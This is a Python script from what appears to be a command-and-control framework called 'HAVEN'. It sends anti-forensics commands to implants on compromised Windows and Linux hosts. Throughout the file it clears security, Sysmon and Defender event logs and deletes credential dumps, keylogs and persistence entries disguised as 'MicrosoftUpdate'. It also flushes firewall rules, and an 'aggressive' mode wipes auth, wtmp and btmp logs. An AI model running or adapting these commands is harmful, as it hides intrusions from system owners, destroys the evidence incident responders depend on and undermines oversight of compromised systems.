#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Cleanup Script
Cleans up traces, logs, and artifacts from compromised systems

Description: Removes traces, logs, and artifacts from implants
Author: HAVEN C2 Framework
Version: 1.0
"""

import time
import sys
import os

# Add parent directory to path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import manager, db, CONFIG


class Cleanup:
    """
    Cleanup traces, logs, and artifacts from compromised systems
    
    Methods:
    - Clear event logs
    - Delete temporary files
    - Remove registry artifacts
    - Delete scheduled tasks
    - Remove services
    - Cleanup persistence
    - Wipe file traces
    - Remove network traces
    """
    
    def __init__(self):
        self.results = {}
        self.start_time = time.time()
        self.implants_processed = 0
        self.errors = []
    
    def run(self, implant_id: str = None, aggressive: bool = False):
        """
        Run cleanup on implants
        
        Args:
            implant_id: Specific implant ID (None = all)
            aggressive: Aggressive cleanup mode
        """
        print("[*] Starting cleanup...")
        
        if implant_id:
            implants = [manager.get(implant_id)]
            if not implants[0]:
                print(f"[-] Implant {implant_id} not found")
                return
        else:
            implants = manager.list()
        
        print(f"[*] Found {len(implants)} implants to clean up")
        
        for implant in implants:
            if not implant:
                continue
            
            print(f"\n[+] Cleanup on {implant.get('hostname', 'unknown')} ({implant.get('id', 'unknown')[:8]})")
            self._cleanup_implant(implant, aggressive)
            self.implants_processed += 1
        
        self._print_summary()
    
    def _cleanup_implant(self, implant: Dict, aggressive: bool):
        """Cleanup a single implant"""
        implant_id = implant.get("id")
        platform = implant.get("platform", "").lower()
        
        results = {
            "implant": implant,
            "logs": {},
            "files": {},
            "registry": {},
            "tasks": {},
            "services": {},
            "persistence": {},
            "network": {}
        }
        
        # Clear event logs (Windows only)
        if platform == "windows":
            print("  [*] Clearing event logs...")
            results["logs"] = self._clear_logs(implant_id)
        
        # Delete temporary files
        print("  [*] Deleting temporary files...")
        results["files"] = self._clean_files(implant_id, platform)
        
        # Remove registry artifacts (Windows only)
        if platform == "windows":
            print("  [*] Removing registry artifacts...")
            results["registry"] = self._clean_registry(implant_id)
        
        # Delete scheduled tasks (Windows only)
        if platform == "windows":
            print("  [*] Removing scheduled tasks...")
            results["tasks"] = self._clean_tasks(implant_id)
        
        # Remove services (Windows only)
        if platform == "windows":
            print("  [*] Removing services...")
            results["services"] = self._clean_services(implant_id)
        
        # Cleanup persistence
        print("  [*] Removing persistence...")
        results["persistence"] = self._clean_persistence(implant_id, platform)
        
        # Cleanup network traces
        print("  [*] Cleaning network traces...")
        results["network"] = self._clean_network(implant_id, platform)
        
        # Aggressive cleanup
        if aggressive:
            print("  [*] Running aggressive cleanup...")
            results["aggressive"] = self._aggressive_cleanup(implant_id, platform)
        
        self.results[implant_id] = results
    
    def _clear_logs(self, implant_id: str) -> Dict:
        """Clear Windows event logs"""
        commands = [
            "wevtutil cl Security",
            "wevtutil cl System",
            "wevtutil cl Application",
            "wevtutil cl 'Windows PowerShell'",
            "wevtutil cl Microsoft-Windows-PowerShell/Operational",
            "wevtutil cl Microsoft-Windows-Sysmon/Operational",
            "wevtutil cl Microsoft-Windows-Windows Defender/Operational",
            "del C:\\Windows\\System32\\winevt\\Logs\\*.evtx /f /q",
            "del C:\\Windows\\System32\\LogFiles\\WMI\\*.log /f /q",
            "del C:\\Windows\\System32\\LogFiles\\*.log /f /q",
            "del C:\\Windows\\debug\\*.log /f /q",
            "del C:\\Windows\\Microsoft.NET\\Framework\\*.log /f /q",
            "del C:\\Windows\\Microsoft.NET\\Framework64\\*.log /f /q",
            "del C:\\Windows\\Minidump\\*.dmp /f /q",
            "del C:\\Windows\\Temp\\*.log /f /q",
            "del C:\\Users\\*\\AppData\\Local\\Temp\\*.log /f /q"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_files(self, implant_id: str, platform: str) -> Dict:
        """Delete temporary files and artifacts"""
        if platform == "windows":
            commands = [
                "del lsass.dmp /f /q 2>nul",
                "del sam.save /f /q 2>nul",
                "del system.save /f /q 2>nul",
                "del security.save /f /q 2>nul",
                "del keylog.txt /f /q 2>nul",
                "del screenshot.bmp /f /q 2>nul",
                "del *.tmp /f /q 2>nul",
                "del %TEMP%\\*.tmp /f /q 2>nul",
                "del %TEMP%\\*.log /f /q 2>nul",
                "del %TEMP%\\*.dmp /f /q 2>nul",
                "del %TEMP%\\beacon* /f /q 2>nul",
                "del %TEMP%\\stager* /f /q 2>nul",
                "del C:\\Users\\%USERNAME%\\AppData\\Local\\Temp\\beacon* /f /q 2>nul",
                "del C:\\Users\\%USERNAME%\\AppData\\Local\\Temp\\stager* /f /q 2>nul",
                "del C:\\Windows\\Temp\\beacon* /f /q 2>nul",
                "del C:\\Windows\\Temp\\stager* /f /q 2>nul"
            ]
        else:
            commands = [
                "rm -f /tmp/*.tmp 2>/dev/null",
                "rm -f /tmp/*.log 2>/dev/null",
                "rm -f /tmp/*.dmp 2>/dev/null",
                "rm -f /tmp/beacon* 2>/dev/null",
                "rm -f /tmp/stager* 2>/dev/null",
                "rm -f /tmp/keylog* 2>/dev/null",
                "rm -f /tmp/screenshot* 2>/dev/null",
                "rm -f /var/tmp/*.tmp 2>/dev/null",
                "rm -f /var/tmp/*.log 2>/dev/null"
            ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_registry(self, implant_id: str) -> Dict:
        """Remove registry artifacts"""
        commands = [
            "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MicrosoftUpdate /f 2>nul",
            "reg delete HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MicrosoftUpdate /f 2>nul",
            "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v MicrosoftUpdate /f 2>nul",
            "reg delete HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v MicrosoftUpdate /f 2>nul",
            "reg delete HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa /v \"Security Packages\" /f 2>nul",
            "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run /v MicrosoftUpdate /f 2>nul",
            "reg delete HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows /v AppInit_DLLs /f 2>nul",
            "reg delete HKLM\\SYSTEM\\CurrentControlSet\\Services\\MicrosoftUpdate /f 2>nul",
            "reg delete HKLM\\SYSTEM\\CurrentControlSet\\Services\\MicrosoftUpdateSystem /f 2>nul"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_tasks(self, implant_id: str) -> Dict:
        """Delete scheduled tasks"""
        commands = [
            "schtasks /delete /tn MicrosoftUpdate /f 2>nul",
            "schtasks /delete /tn MicrosoftUpdateSystem /f 2>nul",
            "schtasks /delete /tn MicrosoftUpdateDaily /f 2>nul",
            "schtasks /delete /tn MicrosoftUpdateHourly /f 2>nul",
            "schtasks /delete /tn HAVEN_Task /f 2>nul",
            "schtasks /delete /tn HAVEN_Persistence /f 2>nul"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_services(self, implant_id: str) -> Dict:
        """Remove services"""
        commands = [
            "sc delete MicrosoftUpdate 2>nul",
            "sc delete MicrosoftUpdateSystem 2>nul",
            "sc delete HAVENService 2>nul",
            "sc delete HAVEN_Persistence 2>nul"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_persistence(self, implant_id: str, platform: str) -> Dict:
        """Remove persistence mechanisms"""
        if platform == "windows":
            commands = [
                "del \"C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\beacon.exe\" /f /q 2>nul",
                "del \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\beacon.exe\" /f /q 2>nul",
                "del \"C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\MicrosoftUpdate.lnk\" /f /q 2>nul",
                "del \"C:\\Windows\\System32\\beacon.exe\" /f /q 2>nul",
                "del \"C:\\Windows\\System32\\mimilib.dll\" /f /q 2>nul",
                "wmic /namespace:root\\subscription path __EventFilter where name=\"HAVEN_FILTER\" delete 2>nul",
                "wmic /namespace:root\\subscription path CommandLineEventConsumer where name=\"HAVEN_CONSUMER\" delete 2>nul"
            ]
        else:
            commands = [
                "systemctl stop haven.service 2>/dev/null",
                "systemctl disable haven.service 2>/dev/null",
                "rm -f /etc/systemd/system/haven.service 2>/dev/null",
                "rm -f /etc/init.d/haven 2>/dev/null",
                "crontab -l 2>/dev/null | grep -v haven | crontab - 2>/dev/null",
                "rm -f /etc/cron.d/haven 2>/dev/null",
                "rm -f /var/spool/cron/crontabs/*haven* 2>/dev/null"
            ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _clean_network(self, implant_id: str, platform: str) -> Dict:
        """Clean network traces"""
        if platform == "windows":
            commands = [
                "netsh advfirewall firewall delete rule name=HAVEN 2>nul",
                "netsh advfirewall firewall delete rule name=MicrosoftUpdate 2>nul",
                "ipconfig /flushdns 2>nul",
                "arp -d * 2>nul",
                "nbtstat -R 2>nul",
                "nbtstat -RR 2>nul"
            ]
        else:
            commands = [
                "iptables -F 2>/dev/null",
                "iptables -t nat -F 2>/dev/null",
                "ip6tables -F 2>/dev/null",
                "ip6tables -t nat -F 2>/dev/null",
                "rm -f /etc/resolv.conf.bak 2>/dev/null",
                "rm -f /etc/hosts.bak 2>/dev/null"
            ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _aggressive_cleanup(self, implant_id: str, platform: str) -> Dict:
        """Aggressive cleanup (destructive)"""
        if platform == "windows":
            commands = [
                "del C:\\Windows\\*.log /f /q 2>nul",
                "del C:\\Windows\\System32\\*.log /f /q 2>nul",
                "del C:\\Windows\\System32\\*.tmp /f /q 2>nul",
                "del C:\\Windows\\System32\\drivers\\*.log /f /q 2>nul",
                "del C:\\Windows\\Minidump\\*.dmp /f /q 2>nul",
                "del C:\\Windows\\Prefetch\\*.pf /f /q 2>nul",
                "del C:\\Windows\\Temp\\*.* /f /q 2>nul",
                "del %TEMP%\\*.* /f /q 2>nul",
                "del C:\\Users\\*\\AppData\\Local\\Temp\\*.* /f /q 2>nul",
                "del C:\\Users\\*\\AppData\\Local\\Microsoft\\Windows\\Explorer\\*.db /f /q 2>nul",
                "del C:\\Users\\*\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\*.lnk /f /q 2>nul",
                "del C:\\Users\\*\\Desktop\\*.lnk /f /q 2>nul",
                "del C:\\Users\\*\\Documents\\*.tmp /f /q 2>nul"
            ]
        else:
            commands = [
                "find /var/log -type f -name '*.log' -exec rm -f {} \\; 2>/dev/null",
                "find /tmp -type f -exec rm -f {} \\; 2>/dev/null",
                "find /var/tmp -type f -exec rm -f {} \\; 2>/dev/null",
                "find /home -type f -name '*.tmp' -exec rm -f {} \\; 2>/dev/null",
                "rm -f /var/log/*.log 2>/dev/null",
                "rm -f /var/log/syslog 2>/dev/null",
                "rm -f /var/log/auth.log 2>/dev/null",
                "rm -f /var/log/daemon.log 2>/dev/null",
                "rm -f /var/log/kern.log 2>/dev/null",
                "rm -f /var/log/messages 2>/dev/null",
                "rm -f /var/log/wtmp 2>/dev/null",
                "rm -f /var/log/btmp 2>/dev/null",
                "rm -f /var/log/lastlog 2>/dev/null"
            ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.3)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                results[cmd] = "OK" if result else "Failed"
        
        return results
    
    def _print_summary(self):
        """Print cleanup summary"""
        elapsed = time.time() - self.start_time
        print("\n" + "=" * 60)
        print("  CLEANUP SUMMARY")
        print("=" * 60)
        print(f"  Implants processed: {self.implants_processed}")
        print(f"  Time elapsed: {elapsed:.2f} seconds")
        print(f"  Errors: {len(self.errors)}")
        
        if self.errors:
            print("\n  Errors:")
            for err in self.errors:
                print(f"    - {err}")
        
        print("\n  Results saved to: cleanup_results.json")
        self._save_results()
        print("=" * 60)
    
    def _save_results(self):
        """Save results to file"""
        with open("cleanup_results.json", "w") as f:
            json.dump(self.results, f, indent=2, default=str)


def main():
    """Main entry point"""
    import argparse
    
    parser = argparse.ArgumentParser(description="HAVEN Cleanup Script")
    parser.add_argument("--implant", help="Specific implant ID to clean")
    parser.add_argument("--aggressive", action="store_true",
                       help="Aggressive cleanup (destructive)")
    
    args = parser.parse_args()
    
    cleanup = Cleanup()
    cleanup.run(
        implant_id=args.implant,
        aggressive=args.aggressive
    )


if __name__ == "__main__":
    main()
